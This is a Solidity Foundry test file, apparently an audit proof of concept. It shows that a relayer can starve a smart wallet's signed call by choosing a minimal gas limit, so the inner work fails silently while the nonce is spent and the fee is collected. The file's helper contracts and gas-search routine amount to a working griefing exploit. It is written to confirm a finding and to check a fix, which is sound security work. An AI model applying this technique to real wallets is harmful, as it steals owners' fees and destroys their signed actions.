// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";

// PoC: execute-signs-no-gas-limit
// Seal.executeDigest covers chain, Seal, nonce, calls, deadline and fee, but no gas amount. Whoever
// submits execute picks the gas. If a call goes to a target that swallows failures (here a
// Multicall3-style aggregate3 with allowFailure = true), the submitter can pick a gas limit at
// which the heavy inner work runs out of gas and is swallowed, while execute still succeeds:
// the nonce is used and the relayer fee is paid for an action that never happened.
//   test_poc_* PASS while the weakness exists (they assert the bad outcome) and FAIL once a
//     signed gas amount is enforced (sign it in _signedTx: the job then runs at the lowest gas
//     that succeeds, and a starving submission reverts without using the nonce or paying the fee).
//   test_limit_cheapInnerCallCannotBeStarved passes either way (cheap inner work can't be starved).
//   test_limit_findStarvationThreshold measures, on the unfixed code, the smallest starvable job
//     (~350k gas behind this target with the mock verifier).
// Not reachable through the project's own targets (QuantumBoys, Seals revert on failure); needs
// the owner to sign a call to a target that swallows failures.
// Run: forge test --match-path test/poc/execute-signs-no-gas-limit.t.sol -vv

/// Heavy work the owner wants done: `rounds` keccaks (~110 gas each), then marks itself done.
contract HeavyJob {
    uint256 public done;
    bytes32 public last;

    function work(uint256 rounds) external {
        bytes32 h = last;
        assembly ("memory-safe") {
            for { let i := 0 } lt(i, rounds) { i := add(i, 1) } {
                mstore(0x00, h)
                mstore(0x20, i)
                h := keccak256(0x00, 0x40)
            }
        }
        last = h;
        ++done;
    }
}

/// Multicall3.aggregate3 semantics (deployed at 0xcA11bde05977b3631167028862bE2a173976CA11 on
/// most chains): each call may be marked allowFailure, in which case its failure is recorded and
/// the batch goes on. This is the "best effort" pattern the finding needs.
contract TryAggregator {
    struct Call3 {
        address target;
        bool allowFailure;
        bytes callData;
    }

    struct Result {
        bool success;
        bytes returnData;
    }

    function aggregate3(Call3[] calldata calls) external payable returns (Result[] memory returnData) {
        returnData = new Result[](calls.length);
        for (uint256 i; i < calls.length; ++i) {
            Result memory r = returnData[i];
            (r.success, r.returnData) = calls[i].target.call(calls[i].callData);
            if (!calls[i].allowFailure && !r.success) revert("Multicall3: call failed");
        }
    }
}

/// Same forgeable test "signature" as MockPQVerifier (that weakness is NOT the finding), but
/// verify() burns ~1.5M gas first, like the planned ZKNox Falcon verifier (~1.4M-3.8M).
contract HeavyMockVerifier is IPQVerifier {
    bytes32 public immutable domain;

    constructor(string memory name) {
        domain = keccak256(bytes(name));
    }

    function sign(bytes memory publicKey, bytes memory message) public view returns (bytes memory) {
        return abi.encodePacked(keccak256(abi.encodePacked(domain, publicKey, message)), bytes8(0x5151515151515151));
    }

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        uint256 start = gasleft();
        bytes32 h;
        while (start - gasleft() < 1_500_000) h = keccak256(abi.encode(h));
        return keccak256(signature) == keccak256(sign(publicKey, message)) && h != bytes32(uint256(1));
    }
}

contract ExecuteSignsNoGasLimitPoC is Base {
    Seal seal;
    HeavyJob job;
    TryAggregator agg;
    uint256 constant FEE = 0.01 ether;
    uint256 constant HONEST_GAS = 10_000_000;

    function setUp() public override {
        super.setUp();
        seal = _aliceSeal();
        job = new HeavyJob();
        agg = new TryAggregator();
        vm.deal(address(seal), 1 ether);
    }

    // ------------------------------------------------------------ helpers

    /// The owner's signed action: aggregate3([{job, allowFailure: true, work(rounds)}]).
    function _signedTx(uint256 rounds) internal view returns (bytes memory txData) {
        TryAggregator.Call3[] memory inner = new TryAggregator.Call3[](1);
        inner[0] = TryAggregator.Call3(address(job), true, abi.encodeCall(HeavyJob.work, (rounds)));
        Seal.Call[] memory calls = _call(address(agg), 0, abi.encodeCall(TryAggregator.aggregate3, (inner)));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _signExec(seal, alicePk, calls, deadline, FEE);
        txData = abi.encodeCall(Seal.execute, (calls, deadline, FEE, alicePk, sig));
    }

    /// Submits `txData` from `relayer` with exactly `gas` forwarded to execute.
    function _submit(bytes memory txData, uint256 gas) internal returns (bool ok) {
        vm.prank(relayer);
        (ok,) = address(seal).call{gas: gas}(txData);
    }

    /// Would a submission with `gas` succeed? (state is rolled back)
    function _wouldSucceed(bytes memory txData, uint256 gas) internal returns (bool ok) {
        uint256 snap = vm.snapshotState();
        ok = _submit(txData, gas);
        vm.revertToState(snap);
    }

    /// Lowest gas at which execute does not revert (what a gas-saving relayer or a griefer picks).
    function _minSuccessfulGas(bytes memory txData) internal returns (uint256) {
        uint256 lo = 21_000; // fails
        uint256 hi = HONEST_GAS; // succeeds
        require(!_wouldSucceed(txData, lo) && _wouldSucceed(txData, hi), "bad search bounds");
        while (hi - lo > 1) {
            uint256 mid = (lo + hi) / 2;
            if (_wouldSucceed(txData, mid)) hi = mid;
            else lo = mid;
        }
        return hi;
    }

    function _starve(uint256 rounds) internal {
        bytes memory txData = _signedTx(rounds);

        // Baseline: an honest relayer with plenty of gas gets the work done.
        uint256 snap = vm.snapshotState();
        assertTrue(_submit(txData, HONEST_GAS));
        assertEq(job.done(), 1, "with enough gas the owner's action runs");
        vm.revertToState(snap);

        // Attack: submit at the lowest gas that still succeeds.
        uint256 gMin = _minSuccessfulGas(txData);
        emit log_named_uint("work rounds", rounds);
        emit log_named_uint("lowest gas at which execute succeeds", gMin);

        uint256 sealBefore = address(seal).balance;
        assertTrue(_submit(txData, gMin), "execute succeeds");

        // The bad outcome: the action never happened, but the message is spent and the fee paid.
        assertEq(job.done(), 0, "owner's action was starved and swallowed");
        assertEq(seal.nonce(), 1, "nonce consumed");
        assertEq(relayer.balance, FEE, "relayer collected the fee");
        assertEq(address(seal).balance, sealBefore - FEE, "owner paid the fee");

        // The owner's signature is dead; the action can only happen with a new signature (and fee).
        assertFalse(_submit(txData, HONEST_GAS), "same signed message can't be replayed");
        assertEq(job.done(), 0);
    }

    // ------------------------------------------------------------ PoC

    /// Mock (cheap) Falcon: ~20k keccak rounds of inner work (~1.3M gas) is starved.
    function test_poc_relayerStarvesHeavyInnerCall() public {
        _starve(20_000);
    }

    /// Same with a verifier that costs what ETHFALCON costs (~1.5M before the calls run): the
    /// verify happens before the calls, so it doesn't protect the inner work.
    function test_poc_relayerStarvesHeavyInnerCall_realisticFalconCost() public {
        HeavyMockVerifier heavy = new HeavyMockVerifier("falcon");
        vm.etch(address(falcon), address(heavy).code);
        _starve(20_000);
    }

    /// Not only a malicious relayer: a limit taken from a successful run's gas use is also too low.
    /// geth's eth_estimateGas first tries gasUsed * 64/63 and keeps the lowest limit that does not
    /// revert; that limit starves the job here, and execute still "succeeds".
    function test_poc_gasUsedOfSuccessfulRunStillStarves() public {
        bytes memory txData = _signedTx(20_000);
        uint256 snap = vm.snapshotState();
        uint256 g0 = gasleft();
        assertTrue(_submit(txData, HONEST_GAS));
        uint256 used = g0 - gasleft(); // includes this frame's call overhead, so a slight overestimate
        assertEq(job.done(), 1);
        vm.revertToState(snap);
        emit log_named_uint("gas used by a full, successful run", used);

        assertTrue(_submit(txData, used * 64 / 63), "execute succeeds at gasUsed * 64/63");
        assertEq(job.done(), 0, "but the job ran out of gas and was swallowed");
        assertEq(seal.nonce(), 1);
        assertEq(relayer.balance, FEE);
    }

    // ------------------------------------------------------------ limit

    /// Cheap inner work can't be starved: execute keeps 1/64 of the gas at the call, and the fee
    /// transfer + event after the call need more than 1/64 of what a small job needs. At the lowest
    /// gas at which execute succeeds, the job is still done.
    function test_limit_cheapInnerCallCannotBeStarved() public {
        bytes memory txData = _signedTx(1_000); // ~70k gas of work
        uint256 gMin = _minSuccessfulGas(txData);
        emit log_named_uint("lowest gas at which execute succeeds (cheap job)", gMin);
        assertTrue(_submit(txData, gMin));
        assertEq(job.done(), 1, "cheap work always runs when execute succeeds");
        assertEq(relayer.balance, FEE);
    }

    /// Where the line is: the smallest job that can be starved, with the mock verifier. It is about
    /// 30x (not 64x) what runs after the call, because the aggregator's unused 1/64 also flows back
    /// to execute. In practice: inner work needing more than ~350k gas behind a swallowing target.
    function test_limit_findStarvationThreshold() public {
        uint256 lo = 1_000; // can't be starved
        uint256 hi = 20_000; // can be starved
        while (hi - lo > 100) {
            uint256 mid = (lo + hi) / 2;
            uint256 snap = vm.snapshotState();
            bytes memory txData = _signedTx(mid);
            uint256 gMin = _minSuccessfulGas(txData);
            _submit(txData, gMin);
            bool starved = job.done() == 0;
            vm.revertToState(snap);
            if (starved) hi = mid;
            else lo = mid;
        }
        // Measure the gas the threshold job takes when it runs.
        uint256 snap2 = vm.snapshotState();
        uint256 g0 = gasleft();
        job.work(hi);
        uint256 used = g0 - gasleft();
        vm.revertToState(snap2);
        emit log_named_uint("smallest starvable job (rounds)", hi);
        emit log_named_uint("gas that job needs", used);
        assertGt(used, 250_000, "only heavy inner work can be starved");
        assertLt(used, 1_000_000, "but a Falcon-verify-sized job (1.4M+) is well past the line");
    }
}
